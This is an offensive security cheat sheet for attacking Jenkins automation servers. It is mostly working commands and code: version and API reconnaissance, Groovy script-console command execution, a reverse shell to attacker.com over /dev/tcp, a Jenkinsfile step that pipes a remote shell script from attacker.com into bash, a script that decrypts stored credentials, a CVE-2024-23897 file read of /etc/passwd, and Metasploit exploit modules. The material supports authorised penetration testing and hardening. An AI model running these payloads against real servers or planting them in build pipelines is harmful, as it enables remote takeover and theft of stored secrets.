# ⚙️ Jenkins Security Testing

## Overview

Jenkins is a popular CI/CD automation server. Misconfigurations can lead to unauthenticated remote code execution, credential exposure, and full server compromise.

---

## Reconnaissance

### Version Detection

```bash
# Headers and login page
curl -I http://target.com:8080/
curl -s http://target.com:8080/login | grep 'Jenkins'

# X-Jenkins header reveals version
curl -I http://target.com:8080/ | grep X-Jenkins

# Jenkins API
curl http://target.com:8080/api/json
curl http://target.com:8080/api/json?pretty=true
```

### Common Jenkins Ports

```
8080 → Default HTTP port
8443 → Default HTTPS port
50000 → Slave/agent communication port
```

---

## Unauthenticated Access

### Check for Open Authentication

```bash
# If Jenkins is accessible without login
curl -s http://target.com:8080/

# Check if signup is enabled
curl -s http://target.com:8080/signup

# Check if anonymous read access is enabled
curl -s http://target.com:8080/api/json | python3 -m json.tool
```

### Groovy Script Console (RCE)

If you have admin access (or the console is publicly exposed):

```
URL: http://target.com:8080/script
```

```groovy
// Basic RCE
println "id".execute().text
println "whoami".execute().text
println "cat /etc/passwd".execute().text

// Reverse shell
String host="attacker.com"; int port=4444;
String cmd="bash -i >& /dev/tcp/"+host+"/"+port+" 0>&1";
["bash", "-c", cmd].execute();

// List files
new File("/").listFiles().each { println it }

// Read a file
println new File('/etc/passwd').text

// Windows command
println "cmd.exe /c dir".execute().text
```

---

## Credential Exposure

### Stored Credentials in Jenkins

```
# Credentials plugin exports
curl http://target.com:8080/credentials/store/system/domain/_/api/json

# Credential IDs list (then try decrypt)
curl http://target.com:8080/credentials/store/system/domain/_/api/json?pretty=true

# config.xml may contain encrypted passwords
curl http://target.com:8080/config.xml
```

### Decrypt Jenkins Credentials (if you have shell)

```groovy
// From Script Console
import hudson.util.Secret
def creds = com.cloudbees.plugins.credentials.CredentialsProvider.lookupCredentials(
    com.cloudbees.plugins.credentials.Credentials.class,
    Jenkins.instance,
    null,
    null
)
creds.each { c ->
    if (c instanceof com.cloudbees.plugins.credentials.impl.UsernamePasswordCredentialsImpl) {
        println "Username: ${c.username} | Password: ${Secret.decrypt(c.password)}"
    }
}
```

---

## Common CVEs

| CVE | Description |
|---|---|
| CVE-2019-1003000 | Unauthenticated RCE via script security bypass |
| CVE-2018-1000861 | Unauthenticated RCE via Stapler routing |
| CVE-2017-1000353 | Java deserialization via CLI port 50000 |
| CVE-2016-9299 | Unauthenticated arbitrary file read |
| CVE-2024-23897 | File read via CLI args parser (Jenkins < 2.442) |

### CVE-2024-23897 – Arbitrary File Read

```bash
# Check if Jenkins CLI is reachable
curl http://target.com:8080/jnlpJars/jenkins-cli.jar -O

# Exploit (reads first line of file)
java -jar jenkins-cli.jar -s http://target.com:8080/ help "@/etc/passwd"

# Read full file (longer output)
java -jar jenkins-cli.jar -s http://target.com:8080/ enable-job "@/etc/passwd"
```

---

## Pipeline / Build Script Injection

If you can modify a `Jenkinsfile` or build step:

```groovy
pipeline {
    agent any
    stages {
        stage('Inject') {
            steps {
                sh 'curl http://attacker.com/shell.sh | bash'
            }
        }
    }
}
```

---

## Environment Variable Leakage

```bash
# Print all environment variables from a build
curl http://target.com:8080/job/JOB_NAME/BUILD_NUMBER/api/json?pretty=true

# If build console output is accessible
curl http://target.com:8080/job/JOB_NAME/BUILD_NUMBER/consoleText
```

---

## Automated Scanning

```bash
# Metasploit modules
use auxiliary/scanner/http/jenkins_enum
set RHOSTS target.com
set RPORT 8080
run

use exploit/multi/http/jenkins_script_console
set RHOSTS target.com
set RPORT 8080
set LHOST attacker.com
run

# Nuclei templates
nuclei -u http://target.com:8080/ -t cves/2024/ -tags jenkins
```

---

## Checklist

- [ ] Check if Jenkins is accessible without authentication
- [ ] Try to access `/script` (Groovy console)
- [ ] Check Jenkins version for known CVEs
- [ ] Check port 50000 (agent port)
- [ ] Look for exposed build logs (may contain credentials)
- [ ] Attempt to access `/credentials/`
- [ ] Check if user signup is enabled
- [ ] Look for exposed `.jenkins/` directory
- [ ] Test for CVE-2024-23897 (arbitrary file read)
- [ ] Check for `/api/json` information disclosure

---

## References

- [HackTricks - Jenkins](https://book.hacktricks.xyz/pentesting-web/jenkins)
- [PayloadsAllTheThings - Jenkins](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Jenkins%20Pentest.md)
- [Jenkins Security Advisories](https://www.jenkins.io/security/advisories/)
